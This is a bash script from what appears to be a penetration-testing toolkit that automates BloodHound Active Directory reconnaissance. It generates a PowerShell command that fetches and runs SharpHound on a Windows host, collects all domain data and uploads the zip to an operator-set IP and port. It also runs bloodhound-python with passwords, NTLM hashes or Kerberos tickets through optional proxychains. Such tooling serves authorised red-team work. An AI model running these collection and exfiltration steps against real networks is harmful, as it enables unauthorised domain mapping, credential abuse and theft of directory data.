#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

download_bloodhound_collector() {
    download_sharphound
}

download_sharphound() {
    local sharphound_version=$BLOODHOUND_SHARPHOUND_VERSION
    local sharphound_url="https://github.com/SpecterOps/SharpHound/releases/expanded_assets/$sharphound_version"
    echo "Downloading SharpHound from: $sharphound_download_url" >> $trail_log
    if [[ ! -f "/tmp/sharphound_$sharphound_version.zip" ]]; then    
        local sharphound_download_url=$(curl -s $sharphound_url | grep -oP 'href="\K[^"]+' | grep "zip$" | grep "${sharphound_version}_windows")
        wget "https://github.com$sharphound_download_url" -O /tmp/sharphound_$sharphound_version.zip >> "$trail_log"
    fi
    if [[ ! -f "SharpHound.ps1" ]]; then
        pushd /tmp > /dev/null || exit
        unzip -u -o sharphound_$sharphound_version.zip >> "$trail_log"
        popd > /dev/null || exit
        cp /tmp/SharpHound.ps1 .
    else
        echo "SharpHound.ps1 already exists." >> "$trail_log"
    fi
    if [[ -z "$http_ip" ]] || [[ -z "$http_port" ]]; then
        echo "HTTP IP address or HTTP port must be set before running SharpHound."
        return 1
    fi
    output_cmd=$(generate_iwr_cradle SharpHound.ps1)
    set_windows_temp_dir
    local target_domain_local=""
    if [[ ! -z $target_domain ]]; then
        target_domain_local="-Domain $target_domain"
    fi

    output_cmd+="Invoke-BloodHound $target_domain_local -CollectionMethod All -OutputDirectory $temp_dir -OutputPrefix 'audit';"
    output_cmd+='Get-ChildItem -Filter "audit*.zip" -Path '$temp_dir' | ForEach-Object { Invoke-WebRequest -Uri "http://'"$http_ip"':'"$http_port"'/$_" -InFile $_.FullName -Method Put -UseBasicParsing };'
    echo "$output_cmd"
}

start_neo4j() {
    if pgrep -f "neo4j" > /dev/null; then
        echo "Neo4j is already running."
        return 0
    fi
    neo4j start | tee -a "$trail_log" &
}

stop_neo4j() {
    if ! pgrep -f "neo4j" > /dev/null; then
        echo "Neo4j is not running."
        return 0
    fi
    neo4j_pid=$(pgrep -f "neo4j" | head -n 1)
    kill "$neo4j_pid" | tee -a "$trail_log"
}

get_bloodhound_version() {
    bloodhound_version=$(cat "$SCRIPTDIR/../docker/bloodhound/.env" | grep "BLOODHOUND_TAG" | cut -d '=' -f 2)  
    if [[ -z "$bloodhound_version" ]]; then
        echo "BloodHound version not found in .env file."
        return 1
    fi
}

start_bloodhound() { 
    pushd "$SCRIPTDIR/../docker/bloodhound" || exit
    if [[ ! -f "docker-compose.yml" ]]; then
        echo "docker-compose.yml not found in the current directory."
        return 1
    fi
    docker compose up -d >> "$trail_log"
    popd || exit
}

stop_bloodhound() {
    pushd "$SCRIPTDIR/../docker/bloodhound" || exit
    if ! docker compose ps | grep -q "Up"; then
        echo "BloodHound is not running."
        return 0
    fi
    docker compose down >> "$trail_log"
    popd || exit
}   

bloodhound_error() {
    local return_data=$1
    if [[ -z "$return_data" ]]; then
        echo "No data returned from BloodHound API." | tee -a "$trail_log"
        return 1
    fi
    if [[ $(echo "$return_data" | jq -r '.errors[0].message') != "null" ]]; then
        echo "BloodHound API error: $(echo "$return_data" | jq -r '.errors[0].message')" | tee -a "$trail_log"
        return 1
    fi
}

bloodhound_login() {
    get_bloodhound_version
    if [[ -z "$bloodhound_password" ]]; then
        bloodhound_password=$(cat "$SCRIPTDIR/../docker/bloodhound/bloodhound.config.json" | jq -r '.default_password')
        if [[ -z $BLOODHOUND_PASSWORD_POSTFIX ]]; then
            echo "BLOODHOUND_PASSWORD_POSTFIX is not set"
        else
            echo "Using $BLOODHOUND_PASSWORD_POSTFIX as postfix for BloodHound password."
            bloodhound_password+="$BLOODHOUND_PASSWORD_POSTFIX"
        fi
    fi
    if [[ -z "$bloodhound_ip" ]]; then
        bloodhound_ip=$(docker ps --filter ancestor=specterops/bloodhound:$bloodhound_version --format json | jq -r ".Ports" | grep -oP '^\K[^:]+')
        echo "BloodHound IP not set, using $bloodhound_ip as BloodHound IP."
    fi
    if [[ -z "$bloodhound_port" ]]; then
        bloodhound_port=$(docker ps --filter ancestor=specterops/bloodhound:$bloodhound_version --format json | jq -r ".Ports" | grep -oP ':\K[^-]+')
        echo "BloodHound port not set, using $bloodhound_port as BloodHound port."
    fi
    local login_return=""
    login_return=$(curl -s -d '{"login_method": "secret", "username":"admin", "secret":"'"$bloodhound_password"'"}' \
        -H "Content-Type: application/json" $proxy_option \
        http://$bloodhound_ip:$bloodhound_port/api/v2/login)
    if [[ ! -z "$login_return" ]]; then
        if ! bloodhound_error "$login_return"; then
            return 1
        fi
        bloodhound_authorization="Authorization: Bearer "$(echo "$login_return" | jq -r '.data.session_token')
        echo "BloodHound login successful."
        return 0
    else
        echo "BloodHound login failed. $login_return" >> "$trail_log"
        return 1
    fi

}


bloodhound_start_upload() {
    if [[ -z "$bloodhound_authorization" ]]; then
        echo "BloodHound authorization token is not set. Please login first." | tee -a "$trail_log"
        return 1
    fi
    local start_upload_return=""
    start_upload_return=$(curl -s -X POST http://$bloodhound_ip:$bloodhound_port/api/v2/file-upload/start \
        -H "Content-Type: application/json" \
        -H "$bloodhound_authorization" \
        -d '')
    if [[ ! -z "$start_upload_return" ]]; then
        
        if ! bloodhound_error "$start_upload_return"; then
            echo "Failed to start BloodHound upload." | tee -a "$trail_log"
            return 1
        fi
        bloodhound_upload_job_id=$(echo "$start_upload_return" | jq -r '.data.id')
    fi
}

bloodhound_upload_file () {
    if [[ -z "$bloodhound_upload_job_id" ]]; then
        echo "BloodHound upload job ID is not set. Please start upload first." | tee -a $trail_log
        return 1
    fi
    if [[ -z "$1" ]]; then
        echo "File path is required for upload." | tee -a $trail_log
        return 1
    fi
    local file_path="$1"
    if [[ ! -f "$file_path" ]]; then
        echo "File $file_path does not exist."
        return 1
    fi
    local upload_return=""
    upload_return=$(curl -s -X POST http://$bloodhound_ip:$bloodhound_port/api/v2/file-upload/$bloodhound_upload_job_id \
        -H "$bloodhound_authorization" \
        -H "Content-Type: application/zip" \
        --data-binary @"$file_path")
    if [[ ! -z "$upload_return" ]]; then
        bloodhound_error "$upload_return"
        if [[ $? -ne 0 ]]; then
            echo "Failed to upload files" 
            return 1
        fi
        echo "File uploaded successfully: $upload_return"
    else
        echo "No response, assuming upload was successful." 
    fi

}

bloodhound_end_upload() {
    if [[ -z "$bloodhound_upload_job_id" ]]; then
        echo "BloodHound upload job ID is not set. Please start upload first." | tee -a $trail_log
        return 1
    fi
    local end_upload_return=""
    end_upload_return=$(curl -s -X POST http://$bloodhound_ip:$bloodhound_port/api/v2/file-upload/$bloodhound_upload_job_id/end \
        -H "Content-Type: application/json" \
        -H "$bloodhound_authorization" \
        -d '')
    if [[ ! -z "$end_upload_return" ]]; then
        bloodhound_error "$end_upload_return"
        if [[ $? -ne 0 ]]; then
            echo "Failed to end BloodHound upload." 
            return 1
        fi
        echo "BloodHound upload ended successfully."
    else
        echo "No response, assuming end upload ended successfully."       
    fi
}

upload_bloodhound_data() {
    local file_path="$1"
    if [[ -z "$file_path" ]]; then
        echo "File path is required for BloodHound upload."
        return 1
    fi
    if [[ ! -f "$file_path" ]]; then
        echo "File $file_path does not exist."
        return 1
    fi
    if [[ -f "$file_path.done" ]]; then
        echo "BloodHound upload for $file_path is already done."
        return 0
    fi
    bloodhound_login
    bloodhound_start_upload
    bloodhound_upload_file "$1"
    bloodhound_end_upload
    if [[ $? -eq 0 ]]; then
        echo "BloodHound data uploaded successfully."
        touch "$file_path.done"
    else
        echo "Failed to upload BloodHound data."
        return 1
    fi
}

run_bloodhound_python() {
    
    if [[ -z "$dc_host" ]]; then
        echo "Domain controller host is not set. Make sure it is FQDN"
        return 1
    elif [[ ! "$dc_host" =~ \. ]]; then
        if [[ -z "$domain_fqdn" ]]; then
            echo "Domain FQDN is not set, cannot construct FQDN for DC host."
            return 1
        fi
        dc_host="$dc_host.$domain_fqdn"
        echo "Domain controller host is not FQDN, using $dc_host as DC host."
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "Domain controller IP is not set."
        return 1
    fi
    if [[ -z "$ns_ip" ]]; then
        ns_ip="$dc_ip"
        echo "Using DC IP as nameserver IP: $ns_ip"
    fi
    if [[ -z "$username" ]]; then
        echo "Username is not set."
        return 1
    fi
    if [[ -z "$password" ]] && [[ -z $KRB5CCNAME ]] && [[ -z $ntlm_hash ]]; then
        echo "Password is not set, KRB5CCNAME is not set, and NTLM hash is not set."
        return 1
    fi
    if [[ -z "$domain_fqdn" ]]; then
        echo "Domain FQDN is not set."
        return 1
    fi   
    PATTERN="*_bloodhound.zip"
    for file in $PATTERN; do
        if [[ -e "$file" ]]; then
            echo "$file already exists, skipping BloodHound data collection."
            return 0
        else
            echo "No existing BloodHound zip files found, proceeding with data collection."
            break
        fi
    done
    
    local command
    if [[ ! -z $KRB5CCNAME ]]; then
        echo "Running BloodHound with Kerberos ticket $KRB5CCNAME"
        command="KRB5CCNAME=\"$KRB5CCNAME\" ${proxychain_command}python -m bloodhound -dc $dc_host -ns $ns_ip  -u \"$username\" -d \"$domain_fqdn\" -k -no-pass -c All --zip"
    elif [[ ! -z $ntlm_hash ]]; then
        echo "Running BloodHound with NTLM hash for domain $domain_fqdn"
        command="${proxychain_command}python -m bloodhound -dc $dc_host -ns $ns_ip -u $username -d $domain_fqdn --hashes :${ntlm_hash} -c All --zip"
    else
        echo "Running BloodHound with username $username and password for domain $domain_fqdn"
        command="${proxychain_command}python -m bloodhound -dc $dc_host -ns $ns_ip -u $username -p $password -d $domain_fqdn -c All --zip"
    fi
    echo "Executing command: $command"
    eval "$command"
    
}